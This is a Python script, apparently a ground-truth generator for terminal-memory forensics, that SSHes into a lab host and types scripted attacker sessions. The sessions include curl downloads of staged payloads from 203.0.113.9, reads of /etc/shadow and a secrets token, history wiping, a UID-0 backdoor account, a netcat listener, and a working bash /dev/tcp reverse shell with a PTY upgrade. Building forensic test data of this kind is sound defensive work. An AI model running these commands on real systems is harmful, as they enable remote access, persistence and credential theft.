"""Logs in to web1 over SSH, types known text, and prints it all as the ground truth.

Each typed line records where Linux is expected to leave it:
  both    in the typed buffer and on the screen
  screen  on the screen only, because the terminal was reset after it was typed
  typed   in the typed buffer only, because it was not echoed or has scrolled away
  wiped   nowhere, because Linux erases what is typed at a hidden local prompt
  none    nowhere, because it was sent to a shell that had no terminal
  cut     only its end is in the typed buffer, because later typing wrote over the rest
  gone    nowhere, because later typing wrote over all of it
Two entries are not typed lines:
  key     a key that ends some input, which the plugin names in the typed text
  printed text on the screen that a program printed, and then printed over
For a session that was closed, this is where the lines were when it ended.

It also records who owns the terminal: the user ID and name of the process that started its session, and
the program on the other end.
"""

import json
import pwd
import re
import socket
import subprocess
import threading
import time

SSH = ["ssh", "-i", "/root/.demo_key", "-o", "StrictHostKeyChecking=no", "-o", "LogLevel=ERROR"]
TERMINAL = re.compile(rb"/dev/(pts/\d+)")


BUFFER = 4096  # the size of the kernel's buffer


def owned_by(user, process="bash", opened_by="sshd"):
    return {"user": user, "uid": pwd.getpwnam(user).pw_uid, "process": process, "opened_by": opened_by}


class Session:
    pause = 0.01  # between keys

    def __init__(self, scenario, user, first="both"):
        """Logs in and types `tty`. `first` says where Linux is expected to leave that line."""
        self.scenario, self.user, self.output, self.lines = scenario, user, b"", []
        self.process = subprocess.Popen(
            [*SSH, "-tt", f"{user}@web1"],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
        )
        threading.Thread(target=self._read, daemon=True).start()
        self.wait_for("$ ")
        self.type("tty", first)
        self.terminal = TERMINAL.findall(self.output)[-1].decode()

    def _read(self):
        while chunk := self.process.stdout.read1(4096):
            self.output += chunk

    def wait_for(self, text, start=0):
        deadline = time.time() + 180
        while text.encode() not in self.output[start:]:
            if time.time() > deadline or self.process.poll() is not None:
                raise SystemExit(f"{self.scenario}: {text!r} never appeared in {self.output[-300:]!r}")
            time.sleep(0.05)

    def keys(self, keys):
        for key in keys.encode():
            self.process.stdin.write(bytes([key]))
            self.process.stdin.flush()
            time.sleep(self.pause)

    def type(self, line, where, then="$ ", keys=None):
        """Types a line, or the keys that produce it, and waits for the program's answer."""
        start = len(self.output)
        self.keys((keys or line) + "\r")
        self.wait_for(then, start)
        time.sleep(0.4)
        self.lines.append({"text": line, "where": where})

    def truth(self, **extra):
        return {
            "scenario": self.scenario,
            **owned_by(self.user, "sh" if self.user == "bob" else "bash"),
            "terminal": self.terminal,
            "lines": self.lines,
            **extra,
        }


def bash():
    s = Session("bash, history cleared", "alice")
    s.type("curl -o /tmp/update http://203.0.113.9/update", "both")
    s.type("cat /etc/passwd | head -3", "both", keys="cat /etc/passwe\x7fd | head -3")
    s.type("history -c", "both")
    s.type("unset HISTFILE", "both")
    return s.truth()


def long_command():
    s = Session("command wider than the window", "heidi")
    s.type("stty cols 100", "both")
    agent = "Mozilla/5.0 (X11; Linux x86_64)"
    s.type(
        f"curl -s -A '{agent}' -o /tmp/.cache http://203.0.113.9/stage2 || echo no answer from the server",
        "both",
    )
    return s.truth()


def plain_sh():
    s = Session("sh, which keeps no history", "bob")
    s.type("tar czf /tmp/loot.tgz /home/bob", "both")
    s.type("cat > /tmp/note", "both", "note\r\n")
    s.type("send it on friday", "both", "friday\r\n")
    start = len(s.output)
    s.keys("\x04")  # Ctrl-D ends the note. Linux stores it as a zero byte
    s.wait_for("$ ", start)
    s.lines.append({"text": "<zero bytes: 1>", "where": "key"})
    # The second half is printed over the first, so nobody at the screen would see the first.
    s.type("printf 'fetching 203.0.113.9/stage4\\rall files are up to date      \\n'", "both")
    s.lines.append({"text": "fetching 203.0.113.9/stage4", "where": "printed"})
    s.type("ls /tmp", "both")
    return s.truth()


def python():
    s = Session("Python prompt", "erin")
    s.type("python3", "both", ">>> ")
    s.type("target = '203.0.113.9'", "both", ">>> ")
    s.type("print('sending to', target)", "both", ">>> ")
    return s.truth()


def next_machine():
    s = Session("SSH to the next machine", "alice", first="screen")
    s.type("ssh -o StrictHostKeyChecking=no carol@web2", "screen", "password: ")
    s.type("demo-remote-7731", "wiped")
    s.type("sudo id", "both", "password for carol: ")
    s.type("demo-remote-7731", "typed")
    s.type("sudo tail -2 /etc/shadow", "both")
    return s.truth(next_machine=True)


def local_password():
    s = Session("sudo on this machine", "dave", first="screen")
    s.type("sudo id", "screen", "password for dave: ")
    s.type("demo-local-5512", "wiped")
    s.type("sudo ls /root", "both")
    return s.truth()


def long_output():
    s = Session("output longer than the buffer", "frank", first="typed")
    s.type("echo starting", "typed")
    s.type("seq 1 3000", "typed", "3000\r\n")
    s.type("echo finished", "both")
    return s.truth()


def long_typing():
    """Types more than the buffer holds, so the earliest lines are written over."""
    s = Session("more typing than the buffer holds", "grace")
    s.pause = 0
    for number in range(1, 71):
        s.type(f"echo {number:02} this line is here only to fill up the buffer of the terminal", "typed")
    position = sum(len(line["text"]) + 1 for line in s.lines) - BUFFER  # of the oldest byte that is left
    for line in s.lines:
        end = len(line["text"]) + 1
        line["where"] = "gone" if position >= end - 1 else "cut" if position > 0 else "typed"
        position -= end
    return s.truth(filler=True)


def interrupted():
    s = Session("command stopped with Ctrl-C", "heidi", first="screen")
    s.type("echo typed before the interrupt", "both")
    s.keys("sleep 1000\r")
    time.sleep(1.5)
    start = len(s.output)
    s.keys("\x03")
    s.wait_for("$ ", start)
    s.lines.append({"text": "sleep 1000", "where": "both"})
    s.type("id", "both")
    return s.truth()


def root_shell():
    """sudo gives a root shell a new terminal of its own, and passes everything on to it."""
    s = Session("sudo -i, the terminal it was started from", "dave", first="screen")
    s.type("sudo -i", "screen", "password for dave: ")
    s.type("demo-local-5512", "wiped", "# ")
    logged_in = len(s.lines)
    s.type("tty", "both", "# ")
    inner = TERMINAL.findall(s.output)[-1].decode()
    s.type("tail -1 /etc/shadow", "both", "# ")
    s.type("useradd -o -u 0 backup2", "both", "# ")
    owner = owned_by("dave", "sudo", "sudo")  # sudo starts the session, and the root shell runs in it
    shell = {"scenario": "sudo -i, the root shell", **owner, "terminal": inner}
    return s.truth(relay=True), {**shell, "lines": s.lines[logged_in:]}


def container():
    """Starts a shell in a container-like sandbox, whose terminals are numbered from 0 again."""
    s = Session("shell in a container", "dave", first="screen")
    relays = [s.terminal]
    s.type("sudo -i", "screen", "password for dave: ")
    s.type("demo-local-5512", "wiped", "# ")
    s.type("tty", "both", "# ")
    relays.append(TERMINAL.findall(s.output)[-1].decode())
    s.type("unshare -m -p -f --mount-proc bash", "both", "# ")
    s.type("mount -t devpts -o newinstance,ptmxmode=666 devpts /dev/pts", "both", "# ")
    s.type("mount --bind /dev/pts/ptmx /dev/ptmx", "both", "# ")
    s.type("python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", "both", "# ")
    s.lines = []
    s.type("tty", "both", "# ")
    s.terminal = TERMINAL.findall(s.output)[-1].decode()
    s.type("cat /run/secrets/token", "both", "# ")
    return s.truth(container=True, relays=relays, **owned_by("root", "bash", "python3"))


def reverse_shell():
    """web1 connects back to the attacker, who then gives that shell a terminal."""
    listener = socket.create_server(("0.0.0.0", 9001))
    connect_back = "setsid bash -c 'bash -i >& /dev/tcp/10.0.0.2/9001 0>&1' > /dev/null 2>&1 &"
    subprocess.run([*SSH, "-n", "frank@web1", connect_back], check=True)
    link = listener.accept()[0]
    link.settimeout(60)
    KEEP_OPEN.append(link)
    lines = []

    def answer_to(line):
        link.sendall(line)
        answer = b""
        while b"$ " not in answer.split(b"\n")[-1]:
            answer += link.recv(4096)
        time.sleep(0.4)
        return answer

    def send(line, where):
        lines.append({"text": line, "where": where})
        return answer_to(line.encode() + b"\n")

    answer_to(b"")  # the first prompt
    send("uname -a", "none")
    send("python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", "none")
    terminal = TERMINAL.findall(send("tty", "both"))[-1].decode()
    send("cat /etc/passwd | tail -2", "both")
    send("history -c", "both")
    return {
        "scenario": "reverse shell given a terminal",
        **owned_by("frank", "bash", "python3"),
        "terminal": terminal,
        "lines": lines,
    }


def busy():
    """Keeps printing while the memory is saved."""
    s = Session("still printing during the capture", "frank", first="typed")
    # This starts no other programs. They would soon use the memory of the sessions that were closed.
    line = "while ! read -rt 0.05; do echo $EPOCHREALTIME; done"
    s.keys(line + "\r")
    s.lines.append({"text": line, "where": "typed"})
    time.sleep(2)
    return s.truth()


def detached_tmux():
    """Leaves commands running inside tmux and logs out."""
    s = Session("tmux, left running after logging out", "grace")
    start = len(s.output)
    s.keys("tmux\r")
    s.wait_for("[0] 0:", start)
    time.sleep(1.5)
    outer, s.lines = s.terminal, []
    s.type("tty", "both", "/dev/pts/")
    s.terminal = next(t.decode() for t in reversed(TERMINAL.findall(s.output)) if t.decode() != outer)
    s.type("nc -l 4444 > /tmp/in &", "both")
    s.type("echo left running", "both")
    s.keys("\x02d")
    s.wait_for("[detached")
    s.keys("exit\r")
    s.process.wait(30)
    return s.truth(opened_by="tmux: server")


def logged_out(scenario, user, *commands):
    """Types some commands and logs out. The memory may be used again before it is saved."""
    s = Session(scenario, user)
    for command in commands:
        s.type(command, "both")
    s.keys("exit\r")
    s.lines.append({"text": "exit", "where": "both"})
    s.process.wait(30)
    return s.truth(closed=True)


KEEP_OPEN = []


def main():
    results = [logged_out("logged out before the others logged in", "bob", "echo goodbye")]
    scenarios = [
        bash,
        plain_sh,
        python,
        next_machine,
        local_password,
        long_output,
        interrupted,
        detached_tmux,
        long_command,
        long_typing,
        root_shell,
        container,
        reverse_shell,
        busy,
    ]
    failures = []

    def run(scenario):
        try:
            result = scenario()
            results.extend(result if isinstance(result, tuple) else [result])
        except BaseException as error:
            failures.append(f"{scenario.__name__}: {error!r}")

    threads = [threading.Thread(target=run, args=(scenario,)) for scenario in scenarios]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    results.append(
        logged_out(
            "logged out just before the capture",
            "frank",
            "curl -s http://203.0.113.9/stage3 -o /tmp/.s3",
            "rm -f /home/frank/.bash_history",
        )
    )
    results.append(
        logged_out(
            "logged out last, after a wide command",
            "erin",
            "curl -s -A 'Mozilla/5.0 (X11; Linux x86_64)' -o /tmp/.x http://203.0.113.9/tools/collect.sh",
        )
    )
    for result in results:
        print("TRUTH " + json.dumps(result))
    print("\n".join(failures) or "ALL TYPED", flush=True)
    print("TYPING-DONE", flush=True)
    time.sleep(36000)


main()
